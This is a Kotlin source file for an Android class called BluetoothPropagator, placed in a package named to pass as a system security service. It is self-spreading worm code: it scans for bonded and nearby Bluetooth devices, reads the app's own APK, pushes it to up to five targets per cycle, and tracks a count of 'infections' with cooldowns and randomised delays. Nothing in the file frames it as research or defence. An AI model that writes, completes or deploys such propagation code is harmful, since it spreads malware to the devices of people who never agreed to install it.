package com.android.security.services.worm

import android.Manifest
import android.bluetooth.BluetoothAdapter
import android.bluetooth.BluetoothDevice
import android.bluetooth.BluetoothSocket
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.os.Build
import androidx.core.content.ContextCompat
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext
import java.io.File
import java.io.FileInputStream
import java.io.OutputStream
import java.security.SecureRandom
import java.util.UUID

class BluetoothPropagator(private val ctx: Context) {

    companion object {
        private const val TAG = "BtPropagator"
        private val APK_UUID = UUID.fromString("00001106-0000-1000-8000-00805F9B34FB")
        private const val SCAN_DURATION_MS = 12000L
        private const val MAX_PEERS_PER_SCAN = 5
        private const val COOLDOWN_MS = 1800000L
    }

    @Volatile private var lastScanTime = 0L
    @Volatile private var totalInfections = 0
    private val seenDevices = mutableSetOf<String>()
    @Volatile private var currentPayload: String = ""

    fun getTotalInfections(): Int = totalInfections
    fun getSeenDevices(): Int = seenDevices.size
    fun setPayload(pkg: String) { currentPayload = pkg }

    suspend fun scanAndPropagate(): Int {
        val now = System.currentTimeMillis()
        if (now - lastScanTime < COOLDOWN_MS) return 0
        if (!hasBtPerm()) return 0

        return withContext(Dispatchers.IO) {
            var infected = 0
            try {
                val btAdapter = BluetoothAdapter.getDefaultAdapter()
                if (btAdapter == null || !btAdapter.isEnabled) return@withContext 0

                if (!btAdapter.startDiscovery()) return@withContext 0
                kotlinx.coroutines.delay(SCAN_DURATION_MS)

                val bonded = btAdapter.bondedDevices ?: emptySet()
                val discovered = mutableListOf<BluetoothDevice>()

                val receiver = object : BroadcastReceiver() {
                    override fun onReceive(context: Context, intent: Intent) {
                        if (BluetoothDevice.ACTION_FOUND == intent.action) {
                            val device = intent.getParcelableExtra<BluetoothDevice>(BluetoothDevice.EXTRA_DEVICE)
                            if (device != null && !seenDevices.contains(device.address)) {
                                discovered.add(device)
                                seenDevices.add(device.address)
                            }
                        }
                    }
                }

                val filter = IntentFilter(BluetoothDevice.ACTION_FOUND)
                if (Build.VERSION.SDK_INT >= 34) {
                    ctx.registerReceiver(receiver, filter, Context.RECEIVER_NOT_EXPORTED)
                } else {
                    ctx.registerReceiver(receiver, filter)
                }
                kotlinx.coroutines.delay(8000L)
                try { ctx.unregisterReceiver(receiver) } catch (_: Exception) {}

                val targets = (bonded + discovered).shuffled().take(MAX_PEERS_PER_SCAN)
                val apkBytes = readApkBytes()
                if (apkBytes == null) return@withContext 0

                for (device in targets) {
                    try {
                        if (pushApkViaObex(device, apkBytes)) {
                            infected++
                            totalInfections++
                        }
                    } catch (_: Exception) {}
                    kotlinx.coroutines.delay(2000L + SecureRandom().nextInt(3000))
                }

                btAdapter.cancelDiscovery()
                lastScanTime = System.currentTimeMillis()
            } catch (_: Exception) {}
            infected
        }
    }

    private fun pushApkViaObex(device: BluetoothDevice, apkBytes: ByteArray): Boolean {
        var socket: BluetoothSocket? = null
        return try {
            socket = device.createRfcommSocketToServiceRecord(APK_UUID)
            socket.connect()
            val outputStream: OutputStream = socket.outputStream
            outputStream.write(apkBytes)
            outputStream.flush()
            true
        } catch (e: Exception) {
            false
        } finally {
            try { socket?.close() } catch (_: Exception) {}
        }
    }

    private fun readApkBytes(): ByteArray? {
        return try {
            val apkPath = ctx.packageCodePath
            val file = File(apkPath)
            if (file.exists()) {
                FileInputStream(file).use { it.readBytes() }
            } else null
        } catch (_: Exception) { null }
    }

    private fun hasBtPerm(): Boolean {
        return ContextCompat.checkSelfPermission(ctx, Manifest.permission.BLUETOOTH) == PackageManager.PERMISSION_GRANTED &&
               ContextCompat.checkSelfPermission(ctx, Manifest.permission.BLUETOOTH_ADMIN) == PackageManager.PERMISSION_GRANTED &&
               (Build.VERSION.SDK_INT < 31 || ContextCompat.checkSelfPermission(ctx, Manifest.permission.BLUETOOTH_SCAN) == PackageManager.PERMISSION_GRANTED) &&
               (Build.VERSION.SDK_INT < 31 || ContextCompat.checkSelfPermission(ctx, Manifest.permission.BLUETOOTH_CONNECT) == PackageManager.PERMISSION_GRANTED)
    }
}
